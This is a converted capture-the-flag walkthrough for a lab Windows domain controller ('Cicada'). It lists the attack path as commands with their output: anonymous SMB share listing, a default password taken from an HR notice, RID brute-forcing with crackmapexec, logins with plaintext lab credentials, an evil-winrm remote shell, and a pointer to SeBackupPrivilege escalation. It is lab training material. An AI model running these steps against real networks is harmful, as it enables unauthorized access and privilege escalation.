---
id: challenge-walkthrough-f0dd47
name: Walkthrough (15b821)
description: 1,Recon port scan 53/tcp DNS 88/tcp kerberos-sec 135/tcp RPC 389/tcp ldap 445/tcp SMB 593/tcp ncacn_http 636,3269/tcp ssl/ldap 5985/tcp http Service check And we get another credit for emily.oscars and we can use evil-winrm to connect it. 3,shell as root That means we can get back up files. There is a useful tutorial for you to learn how to windows-privilege. https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/ Then we get the SYSTEM shell.
category: misc
triggers: [walkthrough, networking, ctf 11]
tools: [john, smbclient, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-59e15fd4e9aa
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-59e15fd4e9aa.json` (`TECH-D71FC20AB17FD520`)
**Source validation:** `imported`

## When to use

- Walkthrough
- networking
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
smbclient -N -L //{target_ip}

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        DEV             Disk
        HR              Disk
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

smbclient -N //{target_ip}/HR
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Mar 14 08:29:09 2024
  ..                                  D        0  Thu Mar 14 08:21:29 2024
  Notice from HR.txt                  A     1266  Wed Aug 28 13:31:48 2024
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Welcome to Cicada Corp! We're thrilled to have you join our team. As part of our security protocols, it's essential that you change your default password to something unique and secure. Your default password is: Cicada$M6Corpb*@Lp#nZp!8

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
crackmapexec smb {target_ip} -u anonymous -p '' --rid-brute
SMB         {target_ip}     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB         {target_ip}     445    CICADA-DC        [+] cicada.htb\anonymous:
SMB         {target_ip}     445    CICADA-DC        [+] Brute forcing RIDs
SMB         {target_ip}     445    CICADA-DC        498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        500: CICADA\Administrator (SidTypeUser)
SMB         {target_ip}     445    CICADA-DC        501: CICADA\Guest (SidTypeUser)
SMB         {target_ip}     445    CICADA-DC        502: CICADA\krbtgt (SidTypeUser)
SMB         {target_ip}     445    CICADA-DC        512: CICADA\Domain Admins (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        513: CICADA\Domain Users (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        514: CICADA\Domain Guests (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        515: CICADA\Domain Computers (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        516: CICADA\Domain Controllers (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        517: CICADA\Cert Publishers (SidTypeAlias)
SMB         {target_ip}     445    CICADA-DC        518: CICADA\Schema Admins (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        519: CICADA\Enterprise Admins (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        520: CICADA\Group Policy Creator Owners (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        521: CICADA\Read-only Domain Controllers (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        522: CICADA\Cloneable Domain Controllers (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        525: CICADA\Protected Users (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        526: CICADA\Key Admins (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        527: CICADA\Enterprise Key Admins (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        553: CICADA\RAS and IAS Servers (SidTypeAlias)
SMB         {target_ip}     445    CICADA-DC        571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         {target_ip}     445    CICADA-DC        572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)
SMB         {target_ip}     445    CICADA-DC        1000: CICADA\CICADA-DC$ (SidTypeUser)
SMB         {target_ip}     445    CICADA-DC        1101: CICADA\DnsAdmins (SidTypeAlias)
SMB         {target_ip}     445    CICADA-DC        1102: CICADA\DnsUpdateProxy (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        1103: CICADA\Groups (SidTypeGroup)
SMB         {target_ip}     445    CICADA-DC        1104: CICADA\john.smoulder (SidTypeUser)
SMB         {target_ip}     445    CICADA-DC        1105: CICADA\sarah.dantelia (SidTypeUser
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
smbclient //{target_ip}/DEV -U david.orelious

Password for [WORKGROUP\david.orelious]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  D        0  Thu Mar 14 12:31:39 2024
  ..                                  D        0  Thu Mar 14 12:21:29 2024
  Backup_script.ps1                  A      601  Wed Aug 28 17:28:22 2024

                4168447 blocks of size 4096. 334899 blocks available
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
evil-winrm -i {target_ip} -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
```

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: PRIVILEGES INFORMATION ---------------------- Privilege Name Description State ============================= ============================== ======= SeBackupPrivilege Back up files and directories Enabled SeRestorePrivilege Restore files and directories Enabled SeShutdownPrivilege Shut down the system Enabled SeChangeNotifyPrivilege Bypass traverse checking Enabled SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

## Placeholders to review

`ADMIN`, `DEV`, `IPC`, `NETLOGON`, `SYSVOL`, `SMB1`, `NT_STATUS_RESOURCE_NAME_NOT_FOUND`, `SMB`, `CICADA`, `RAS`, `IAS`, `RODC`, `WORKGROUP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
